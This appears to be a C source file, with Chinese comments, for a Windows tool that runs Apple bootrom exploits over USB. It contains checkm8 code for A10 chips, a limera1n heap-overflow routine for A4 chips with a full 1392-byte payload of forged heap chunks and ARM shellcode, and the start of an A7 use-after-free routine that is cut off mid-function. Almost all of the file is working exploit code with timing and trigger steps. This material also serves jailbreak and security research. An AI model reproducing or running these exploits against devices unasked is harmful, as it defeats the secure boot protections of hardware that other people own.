    a13l_setcfg();
    a13l_std_in(0x0305, 0x0409, 255);
    Sleep(110);              /* 抓包这里隔了 ~123ms */
    a13l_setcfg();
    a13l_std_in(0x0100, 0, 18);
    a13l_std_in(0x0304, 0x0409, 256);
    printf("   [L-ENUM pre-trigger] cc=%s\n", g_enum_cc);
    g_enum_cc[0] = 0;
}

/* ---- apwn13L 成功率统计：每次结果追加到 exe 同目录 apwn13l_stats.txt ----
   行格式：时间<TAB>apwn13L<TAB>ok:... / fail:... / nodfu / skip:...
   只有 ok* 和 fail* 计入成功率；nodfu/skip 不算尝试。 */
static void pwn_stat_path(char *buf, size_t n)
{
    char exe[MAX_PATH];
    char *slash;
    DWORD m = GetModuleFileNameA(NULL, exe, MAX_PATH);
    if (m == 0 || m >= MAX_PATH) { _snprintf(buf, n, "apwn13l_stats.txt"); buf[n - 1] = 0; return; }
    slash = strrchr(exe, '\\');
    if (slash) slash[1] = 0; else exe[0] = 0;
    _snprintf(buf, n, "%sapwn13l_stats.txt", exe);
    buf[n - 1] = 0;
}

static void pwn_stat_log(const char *result)
{
    char path[MAX_PATH + 64];
    char line[512];
    FILE *f;
    SYSTEMTIME st;
    int total = 0, ok = 0, fail = 0, other = 0;

    pwn_stat_path(path, sizeof(path));
    GetLocalTime(&st);
    f = fopen(path, "a");
    if (f) {
        fprintf(f, "%04d-%02d-%02d %02d:%02d:%02d\tapwn13L\t%s\n",
                st.wYear, st.wMonth, st.wDay, st.wHour, st.wMinute, st.wSecond, result);
        fclose(f);
    }
    f = fopen(path, "r");
    if (f) {
        while (fgets(line, sizeof(line), f)) {
            char *tab = strrchr(line, '\t');
            if (!tab) continue;
            tab++;
            if (strncmp(tab, "ok", 2) == 0) { ok++; total++; }
            else if (strncmp(tab, "fail", 4) == 0) { fail++; total++; }
            else other++;
        }
        fclose(f);
    }
    if (total > 0) {
        printf("[apwn13L-STATS] 成功 %d/%d (%.1f%%)  fail=%d  nodfu/skip=%d  -> %s\n",
               ok, total, 100.0 * ok / total, fail, other, path);
    }
}

static int a13_pwn_l(unsigned long port)
{
    unsigned long die[2];
    char ser[256];
    const a13_chip_t *c;
    unsigned char dd[18];
    unsigned long cc = 0;
    int i;

    die[0] = port; die[1] = 0x103;
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(300);

    /* 复刻 Linux 抓包里设备插入后的完整请求历史（checkm8 的堆布局依赖它）：
       kernel 枚举（0100/18, 0200/9, 0200/25）→ irecovery 打开（setcfg, 0100/18, 0304/256） */
    {
        static unsigned char sb[512];
        unsigned long sc2 = 0;
        int n, kk, i2;
        a13l_std_in(0x0100, 0, 18);
        a13l_std_in(0x0200, 0, 9);
        a13l_std_in(0x0200, 0, 25);
        a13l_setcfg();
        a13l_std_in(0x0100, 0, 18);
        ZeroMemory(sb, sizeof(sb));
        do_ctrl(0x80, 6, 0x0304, 0x0409, 256, sb, &sc2);
        ZeroMemory(ser, sizeof(ser));
        n = sb[0]; kk = 0;
        for (i2 = 2; i2 < n && kk < (int)sizeof(ser) - 1; i2 += 2) {
            unsigned short ch = (unsigned short)(sb[i2] | (sb[i2 + 1] << 8));
            ser[kk++] = (ch < 128) ? (char)ch : '?';
        }
        ser[kk] = 0;
        printf("[L-PRE] enum cc=%s serial_cc=%lu len=%d\n", g_enum_cc, sc2, n);
        g_enum_cc[0] = 0;
    }
    if (!ser[0]) { printf("[apwn13L] 读不到设备串号\n"); pwn_stat_log("nodfu"); return 1; }
    printf("[apwn13L] %s\n", ser);
    c = a13_find_chip(ser);
    if (!c) { printf("[apwn13L] 目前只支持 A10 (CPID:8010)\n"); pwn_stat_log("skip:chip"); return 1; }
    if (strstr(ser, "PWND:[")) { printf("  已经是 pwned DFU\n"); return 0; }

    g_a9_iser = 4;   /* A10 (8010) 的 iSerialNumber */

    printf("[1/3] RESET\n");
    if (!a13l_reset()) { pwn_stat_log("fail:reset"); return 2; }

    Sleep(20);
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(150);
    a13l_enum_pre_setup();
    printf("[2/3] SETUP\n");
    if (!a13l_setup2(c, g_a9_iser)) { pwn_stat_log("fail:setup"); return 3; }

    Sleep(100);
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(150);
    a13l_enum_pre_trigger();
    printf("[3/3] TRIGGER\n");
    a13l_trigger(c);

    printf("等 PWND:[yolo]（最多 ~20s）\n");
    for (i = 0; i < 40; i++) {
        unsigned long pd[4] = {0, 0, 0, 0};
        die[1] = 0x103;
        ioctl(IMAG_XHCI_PORT, die, sizeof(die), pd, sizeof(pd), NULL);
        Sleep(250);
        ZeroMemory(ser, sizeof(ser));
        read_serial(ser, sizeof(ser));
        printf("  wait[%2d] stg=%lu sc=%lu: %s\n", i + 1, pd[0], pd[2], ser[0] ? ser : "(空)");
        if (strstr(ser, "PWND:[")) { printf("  OK: %s\n", ser + (strstr(ser, "PWND:[") - ser)); pwn_stat_log("ok:yolo"); return 0; }
        if (strstr(ser, "SDOM:")) { printf("  回到 iBoot 恢复：trigger 未生效\n"); pwn_stat_log("fail:sdom"); return 7; }
        Sleep(300);
    }
    printf("  未出现 PWND\n");
    pwn_stat_log("fail:nownd");
    return 7;
}

/* ================= A4（S5L8930 / iBoot-574.4）：limera1n（xHCI 版） =================
   与 Services/Limera1n.cs 同一套载荷与时序（geohot 的 limera1n 堆溢出）：
     CLRSTATUS → 1392B payload 一次 DNLOAD → 0xA1/1 读 1 字节
     → 0x800 'A' 异步发、在数据阶段结束前 Stop EP 掐断
     → 0x21/2 零长度 → 端口复位 → 零长 DNLOAD + 3×GETSTATUS → 端口复位 → 串号出现 PWND
   xHCI 的中止是精确的：abortUs 这个窗口决定成败（WinUSB 那边只能量个大概）。
   载荷 = 16 个伪造堆块 + shellcode（去掉 22 个占位字） + Constants574_4。 */
static const unsigned char g_a4_payload_8930[1392] = {
    0x05, 0x04, 0x00, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, 0x04, 0x00, 0x84, 0x9C, 0xBF, 0x03, 0x84,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0x05, 0x04, 0x00, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, 0x04, 0x00, 0x84, 0x9C, 0xBF, 0x03, 0x84,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0x05, 0x04, 0x00, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, 0x04, 0x00, 0x84, 0x9C, 0xBF, 0x03, 0x84,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0x05, 0x04, 0x00, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, 0x04, 0x00, 0x84, 0x9C, 0xBF, 0x03, 0x84,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0x05, 0x04, 0x00, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, 0x04, 0x00, 0x84, 0x9C, 0xBF, 0x03, 0x84,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0x05, 0x04, 0x00, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, 0x04, 0x00, 0x84, 0x9C, 0xBF, 0x03, 0x84,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0x05, 0x04, 0x00, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, 0x04, 0x00, 0x84, 0x9C, 0xBF, 0x03, 0x84,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0x05, 0x04, 0x00, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, 0x04, 0x00, 0x84, 0x9C, 0xBF, 0x03, 0x84,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0x05, 0x04, 0x00, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, 0x04, 0x00, 0x84, 0x9C, 0xBF, 0x03, 0x84,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0x05, 0x04, 0x00, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, 0x04, 0x00, 0x84, 0x9C, 0xBF, 0x03, 0x84,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0x05, 0x04, 0x00, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, 0x04, 0x00, 0x84, 0x9C, 0xBF, 0x03, 0x84,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0x05, 0x04, 0x00, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, 0x04, 0x00, 0x84, 0x9C, 0xBF, 0x03, 0x84,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0x05, 0x04, 0x00, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, 0x04, 0x00, 0x84, 0x9C, 0xBF, 0x03, 0x84,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0x05, 0x04, 0x00, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, 0x04, 0x00, 0x84, 0x9C, 0xBF, 0x03, 0x84,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0x05, 0x04, 0x00, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, 0x04, 0x00, 0x84, 0x9C, 0xBF, 0x03, 0x84,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0x05, 0x04, 0x00, 0x00, 0x01, 0x01, 0x00, 0x00, 0x01, 0x04, 0x00, 0x84, 0x9C, 0xBF, 0x03, 0x84,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC, 0xCC,
    0x08, 0xE0, 0xC0, 0x46, 0xC0, 0x46, 0xC0, 0x46, 0xC0, 0x46, 0xC0, 0x46, 0xC0, 0x46, 0xC0, 0x46,
    0xC0, 0x46, 0xC0, 0x46, 0x79, 0x46, 0x04, 0x39, 0x3F, 0x48, 0x88, 0x42, 0x05, 0xD0, 0x3F, 0x4A,
    0x3F, 0x4B, 0x98, 0x47, 0x3C, 0x4B, 0x01, 0x33, 0x18, 0x47, 0x3E, 0x48, 0x85, 0x46, 0x01, 0x20,
    0x01, 0x21, 0x00, 0x22, 0x3C, 0x4B, 0x98, 0x47, 0x00, 0x20, 0x3C, 0x4B, 0x98, 0x47, 0x3C, 0x48,
    0x30, 0xA1, 0x78, 0x22, 0x3B, 0x4B, 0x98, 0x47, 0x3B, 0x4B, 0x3C, 0x48, 0x3C, 0x49, 0x98, 0x47,
    0x04, 0x1C, 0x3C, 0x49, 0x08, 0x68, 0x00, 0x22, 0x0A, 0x60, 0x3B, 0x4B, 0x98, 0x47, 0x00, 0x2C,
    0xF2, 0xDB, 0x36, 0x4D, 0x28, 0x68, 0x39, 0x49, 0x88, 0x42, 0x0F, 0xD1, 0xA8, 0x68, 0xE9, 0x68,
    0x2A, 0x69, 0x6B, 0x69, 0xAC, 0x69, 0x00, 0x94, 0xEC, 0x69, 0x01, 0x94, 0x2C, 0x6A, 0x02, 0x94,
    0x6C, 0x68, 0xA0, 0x47, 0x68, 0x60, 0x00, 0x21, 0x29, 0x60, 0xDD, 0xE7, 0x2B, 0x48, 0x21, 0x1C,
    0x00, 0x22, 0x2F, 0x4B, 0x98, 0x47, 0x00, 0x28, 0xD6, 0xD0, 0x28, 0x4B, 0x00, 0x93, 0x01, 0x94,
    0x04, 0x1C, 0x69, 0x46, 0x01, 0xAA, 0x00, 0xF0, 0x09, 0xF8, 0x18, 0xB9, 0x23, 0x49, 0x00, 0x22,
    0x28, 0x4B, 0x98, 0x47, 0x20, 0x1C, 0x28, 0x4B, 0x98, 0x47, 0xC5, 0xE7, 0xF0, 0xB5, 0x5E, 0x46,
    0x55, 0x46, 0x44, 0x46, 0x70, 0xB4, 0x06, 0xAF, 0x24, 0x4C, 0x6D, 0x46, 0x2D, 0x1B, 0xAD, 0x46,
    0x00, 0x23, 0x23, 0x4C, 0x2C, 0x19, 0x23, 0x60, 0x04, 0x92, 0x05, 0x91, 0x06, 0x93, 0x0E, 0x68,
    0x8A, 0x46, 0x9B, 0x46, 0x16, 0x49, 0x88, 0x46, 0x42, 0x68, 0x8A, 0x42, 0x07, 0xDC, 0x90, 0x46,
    0x20, 0x1C, 0x31, 0x1C, 0x1B, 0x4C, 0xA0, 0x47, 0x04, 0x1C, 0x1B, 0x4B, 0x0C, 0xB1, 0x01, 0x24,
    0x1A, 0x4B, 0x18, 0x47, 0x20, 0x50, 0x57, 0x4E, 0x44, 0x3A, 0x5B, 0x6C, 0x69, 0x6D, 0x65, 0x72,
    0x61, 0x31, 0x6E, 0x5D, 0x00, 0x00, 0x00, 0x00, 0x00, 0x98, 0x03, 0x84, 0x00, 0x04, 0x00, 0x00,
    0xDC, 0x84, 0x00, 0x00, 0x00, 0xC0, 0x03, 0x84, 0x8D, 0x4E, 0x00, 0x00, 0x0D, 0x69, 0x00, 0x00,
    0xE0, 0xE0, 0x02, 0x84, 0xC9, 0x90, 0x00, 0x00, 0x85, 0x4C, 0x00, 0x00, 0x00, 0x00, 0x00, 0x84,
    0x00, 0xC0, 0x02, 0x00, 0xCC, 0xDB, 0x02, 0x84, 0x95, 0x3B, 0x00, 0x00, 0x63, 0x65, 0x78, 0x65,
    0x69, 0x74, 0x00, 0x00, 0x5D, 0x5A, 0x00, 0x00, 0x51, 0x74, 0x00, 0x00, 0x68, 0x00, 0x00, 0x00,
    0x64, 0x00, 0x00, 0x00, 0x2D, 0x41, 0x00, 0x00, 0xDB, 0x46, 0x00, 0x00, 0xDB, 0x47, 0x00, 0x00,
};

/* a4win <port>：量 A4 limera1n“0x800 'A' 传输”的时间窗口（µs 阶梯）。
   只做 payload + 反复 CLRSTATUS/abort，不做状态推进（不会把设备推进 state 8 重启）。 */
static int a4win_cmd(unsigned long port)
{
    static const unsigned long ladder[] = { 400, 800, 1200, 1600, 2000, 3000, 4000, 5000,
                                            6000, 8000, 10000, 12000, 16000, 20000, 30000 };
    unsigned long die[2];
    unsigned char ser[512], st[8];
    unsigned long cc = 0, sent = 0;
    static unsigned char big[0x800];
    DWORD g = 0;
    unsigned i, n = (unsigned)(sizeof(ladder) / sizeof(ladder[0]));

    memset(big, 'A', sizeof(big));
    die[0] = port; die[1] = 0x103;
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
    Sleep(300);
    ZeroMemory(ser, sizeof(ser));
    read_serial(ser, sizeof(ser));
    printf("[a4win] dev: %s\n", ser[0] ? ser : "(读不到)");
    if (!strstr(ser, "CPID:8930") || !strstr(ser, "574.4")) { printf("  不是 8930/574.4\n"); return 1; }
    if (strstr(ser, "PWND:[")) { printf("  已经 pwned\n"); return 0; }

    cc = 0;
    do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);
    cc = 0;
    do_ctrl_out(0x21, 1, 0, 0, 1392, g_a4_payload_8930, &cc);
    ZeroMemory(st, sizeof(st));
    do_ctrl(0xA1, 1, 0, 0, 1, st, &cc);
    printf("  payload done cc=%lu\n", cc);

    for (i = 0; i < n; i++) {
        unsigned long t = ladder[i];
        cc = 0;
        do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);
        sent = 0;
        g_asyncDataLen = 0x800;
        cc = async_ctrl(0x21, 1, 0, 0, 0x800, big, t, &sent);
        g_asyncDataLen = 0;
        printf("  t=%5luus sent=0x%-5lX cc=%lu\n", t, sent, cc);
        if (sent >= 0x800) { printf("  => 到 %luus 已整块传完（上界）\n", t); break; }
    }
    return 0;
}

static int a4pwn_cmd(unsigned long port, unsigned long abortUs)
{
    unsigned long die[2];
    unsigned char ser[512], st[8];
    unsigned long cc = 0, sent = 0;
    static unsigned char big[0x800];
    DWORD g = 0;
    int i;

    memset(big, 'A', sizeof(big));
    die[0] = port; die[1] = 0x103;
    printf("[a4pwn] port=%lu abortUs=%lu\n", port, abortUs);

    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
    Sleep(300);
    ZeroMemory(ser, sizeof(ser));
    read_serial(ser, sizeof(ser));
    printf("  dev: %s\n", ser[0] ? ser : "(读不到)");
    if (strstr(ser, "PWND:[")) { printf("  已经是 pwned DFU\n"); return 0; }
    if (!strstr(ser, "CPID:8930")) { printf("  不是 8930，停手\n"); return 1; }
    if (!strstr(ser, "574.4")) { printf("  iBoot 不是 574.4（常量表只配了这一个）\n"); return 1; }

    /* 1. CLRSTATUS：状态机归零 */
    ZeroMemory(&cc, sizeof(cc));
    do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);
    printf("  [1] clrstatus cc=%lu\n", cc);

    /* 2. 载荷：1392B 一次 DNLOAD（wValue=0） */
    cc = 0;
    do_ctrl_out(0x21, 1, 0, 0, 1392, g_a4_payload_8930, &cc);
    printf("  [2] payload 1392 cc=%lu resid=0x%lX\n", cc, g_lastResid);

    /* 3. 0xA1/1 读 1 字节（ipwndfu 原样） */
    ZeroMemory(st, sizeof(st));
    cc = 0;
    do_ctrl(0xA1, 1, 0, 0, 1, st, &cc);
    printf("  [3] a1/1 cc=%lu b=%02X\n", cc, st[0]);

    /* 4. 触发：0x800 'A'，abortUs 后 Stop EP（等价 libusb 的 cancel） */
    cc = 0; sent = 0;
    g_asyncDataLen = 0x800;
    cc = async_ctrl(0x21, 1, 0, 0, 0x800, big, abortUs, &sent);
    g_asyncDataLen = 0;
    printf("  [4] overflow cc=%lu sent=0x%lX abort=%luus\n", cc, sent, abortUs);

    /* 5. 0x21/2 零长度（参考实现预期这里出错） */
    cc = 0;
    do_ctrl_out(0x21, 2, 0, 0, 0, NULL, &cc);
    printf("  [5] upload0 cc=%lu\n", cc);

    /* 6. 端口复位 → 重新枚举 */
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
    Sleep(300);
    ZeroMemory(ser, sizeof(ser));
    read_serial(ser, sizeof(ser));
    printf("  [6] reset#1: %s\n", ser[0] ? ser : "(读不到)");

    /* 7. 零长度 DNLOAD（请求镜像校验）+ 3×GETSTATUS */
    cc = 0;
    do_ctrl_out(0x21, 1, 0, 0, 0, NULL, &cc);
    printf("  [7] dnload0 cc=%lu\n", cc);
    for (i = 0; i < 3; i++) {
        ZeroMemory(st, sizeof(st));
        cc = 0;
        do_ctrl(0xA1, 3, 0, 0, 6, st, &cc);
        printf("      gs%d cc=%lu state=%u\n", i + 1, cc, st[4]);
        Sleep(60);
    }

    /* 8. 再复位一次 → 等串号带 PWND 重新枚举。
       pwn 成功后设备重新枚举要 20~40 秒（测过一次 8ms 成功、12s 内没等到就判了失败）。
       等待期间每 8 轮重新触发一次端口枚举。 */
    ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
    Sleep(400);
    for (i = 0; i < 120; i++) {          /* 最多约 60 秒 */
        ZeroMemory(ser, sizeof(ser));
        read_serial(ser, sizeof(ser));
        if (strstr(ser, "PWND:[")) { printf("  ==> PWND: %s\n", ser); return 0; }
        if ((i % 8) == 7) {
            ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, &g);
            Sleep(200);
        }
        if (i < 4 || (i % 20) == 0) printf("  wait[%d]: %s\n", i + 1, ser[0] ? ser : "(读不到)");
        Sleep(400);
    }
    printf("  ==> 失败：串号里没有 PWND\n");
    return 2;
}

/* ================= A7：checkra1n / iPwnder32 路线 =================
   和 gaster 路线最大的区别：
     · 02/03 (SET_FEATURE HALT) **只发一次**，不是喷 7936 次
     · 真正的堆塑形是 GET_DESCRIPTOR(0x40) 泄漏循环（和 A6 同一个原语）
     · overwrite 用 00/00（标准请求）而不是 02/03
     · UaF 触发在复位**之前**，复位后再 stall + leak
   参考：LukeZGD/iPwnder32 的 checkm8_exploit（GPL-3.0，这里只借鉴流程，代码是本项目自写）*/

static int a7c_pwn(unsigned long port, int leak, int truncUs)
{
    unsigned long die[2], cc = 0, sent = 0;
    static unsigned char zeros[0x800];
    static unsigned char data[0x900];
    unsigned char ow[0x30];
    unsigned char lb[0x40];
    char ser[256];
    int i, ok;
    int body, hsz, psz, hbodysz, off;
    unsigned char *p;

    if (leak <= 0)   leak = 1000;
    if (truncUs <= 0) truncUs = 100;

    ZeroMemory(zeros, sizeof(zeros));
    ZeroMemory(data, sizeof(data));
    die[0] = port; die[1] = 0x103;

    tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(250);
    read_serial(ser, sizeof(ser));
    printf("  dev: %s\n", ser);
    if (!strstr(ser, "CPID:8960")) { printf("  不是 A7\n"); return 1; }
    if (strstr(ser, "PWND:["))     { printf("  已经 pwned\n"); return 0; }

    /* ---- 1. 触发 UaF：0x800 字节，只等 truncUs 就掐断 ---- */
    printf("[1/6] UaF 触发 (0x800, 掐断 %dµs)\n", truncUs);
    g_asyncDataLen = 0x800;
    cc = async_ctrl(0x21, 1, 0, 0, 0x800, zeros, truncUs, &sent);
    g_asyncDataLen = 0;
    printf("  cc=%lu sent=0x%lX\n", cc, sent);

    /* ---- 2. 清计数器 ---- */
    do_ctrl_out(0x21, 4, 0, 0, 0, NULL, &cc);
    printf("[2/6] CLR_STATUS cc=%lu\n", cc);

    /* ---- 3. 等 500ms 让它把 UaF 变成悬空指针 ---- */
    Sleep(500);

    /* ---- 4. 复位 + 重连 ---- */
    printf("[3/6] 复位重连\n");
    tlog_mark("reset"); ioctl(IMAG_XHCI_PORT, die, sizeof(die), NULL, 0, NULL);
    Sleep(400);

    /* ---- 5. 02/03 只发一次 ---- */
    if (getenv("A7C_NOSTALL")) {
